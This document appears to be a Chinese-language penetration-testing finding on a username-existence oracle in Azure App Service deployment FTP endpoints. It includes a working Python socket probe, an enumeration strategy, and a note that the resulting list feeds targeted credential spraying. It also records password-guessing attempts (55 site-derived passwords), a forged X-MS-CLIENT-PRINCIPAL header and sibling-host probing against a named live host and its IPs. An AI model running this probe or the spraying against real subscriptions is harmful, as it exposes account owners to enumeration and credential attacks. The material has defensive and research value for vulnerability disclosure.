# Azure App Service 部署 FTP 用户名枚举 oracle

## 前置条件
- 目标存在 Azure App Service 部署 FTP 端点：`waws-prod-&lt;region&gt;-&lt;nnn&gt;.ftp.azurewebsites.net:21`（常与 `<app>.scm.azurewebsites.net` / `<app>.azurewebsites.net` 同订阅）。
- 能出网访问 21/tcp，无需任何凭据。
- 用**裸 socket**：`ftplib` 会把 RST 包成 `error_perm`，丢失「无应答」这一关键判据。

## 一、判据（三行说清）
| 行为 | 真实部署账号 | 虚构账号 |
|---|---|---|
| `USER $&lt;name&gt;` | `331 Password required` | `331 Password required` |
| `PASS &lt;错口令&gt;` | **连接被对端 RST**（ConnectionResetError / Errno 104，无应答） | `530 User cannot log in.` |
| `QUIT` | —（已断） | `221 Goodbye.` |

USER 阶段两者相同，**只有 PASS 阶段可区分**。这是存在性 oracle，不是凭据缺陷。

## 二、最小复现
```python
import socket
HOST, PORT = "waws-prod-&lt;region&gt;-&lt;nnn&gt;.ftp.azurewebsites.net", 21

def probe(user, pw="zz_wrongpw_9"):
    s = socket.create_connection((HOST, PORT), timeout=15); s.settimeout(15)
    f = s.makefile("rb")
    print("BANNER", f.readline().strip())          # 220 Microsoft FTP Service
    s.sendall(f"USER {user}\r\n".encode())
    print("USER ", f.readline().strip())           # 331 Password required
    try:
        s.sendall(f"PASS {pw}\r\n".encode())
        line = f.readline().strip()
        print("RESULT", "EXISTS" if not line else f"NO_SUCH_USER ({line!r})")
    except (ConnectionResetError, socket.timeout) as e:
        print("RESULT EXISTS (RST:", e, ")")
    finally:
        s.close()

probe("$&lt;候选站点名&gt;")     # 期望 EXISTS
probe("$zzzznouser9931")     # 期望 530（阴性对照，必须做）
```

## 三、枚举策略
- Azure 部署用户名形如 `$&lt;站点名&gt;`（也有裸站点名、大写变体，服务端大小写不敏感）。
- 候选来源：证书 SAN、DNS 枚举、前端 bundle 里出现的 app 名、GitHub/CI 配置、`*.azurewebsites.net` 字典。
- 每个候选只发 `USER` + 一次 `PASS`，成功即记 EXISTS；命中后**不要继续猜口令**（超出弱凭据验证预算）。
- 交叉验证：换第二个后端 IP、换 FTPS（explicit TLS，`AUTH TLS`）各复测一次。FTPS 下真实账号可能直接 `530`（明文通道的加固行为不同），两信道都能二分但形态可能不同。

## 四、影响与边界
- **成立**：零凭据确认某 App Service 部署账号是否存在，进而枚举同订阅全部有效发布用户名。结合「Kudu/SCM 只校验发布凭据本身」的事实，这份清单可直接用于**定向**发布凭据喷洒，而不是盲猜。
- **不成立**：本 oracle 不给出任何口令，也不代表能登录。本轮 plain 40 组 + FTPS 15 组站点派生口令全部失败，未取得 FTP/Kudu 会话。
- 同批阴性对照（避免重复走）：三个站点的 `.scm.azurewebsites.net` 匿名一律 302 → `login.microsoftonline.com`（EasyAuth 全覆盖）；`X-MS-CLIENT-PRINCIPAL` 伪造头与 Host 碰撞均无效；兄弟应用名（-admin/-api/-staging/-test/-dev/-cms/-app/-backend/-prod/-uat/-mobile）全 NXDOMAIN；`PublishSettings/pubxml/.deployment/wwwroot.zip` 全 404。

## 五、证伪条件
1. 虚构用户名在 PASS 阶段同样 RST ⇒ 是「一律 reset」而非 oracle；
2. 真实用户名返回 530 ⇒ 判据反向，不成立。

## 六、与其他 FTP 判据的区别（易混）
- 宝塔 Pure-FTPd：存在/不存在用户**同为 530**，无法枚举，只有 `230` 算通。
- 本族 Microsoft FTP：存在 = RST，不存在 = 530。**两套判据不可互换。**

## 证据锚点
2026-11-12，本机 Python3 裸 socket + ftplib 对 `waws-prod-pn1-031.ftp.azurewebsites.net`（4.187.206.1 / 4.187.206.3）实测；脚本 `/root/artex/data/tasks/234/i119864/{ftpuser.py,ftpip.py,ftpctrl.py}`。FTP 为裸 TCP，平台流量采集不覆盖，故无 traffic_refs。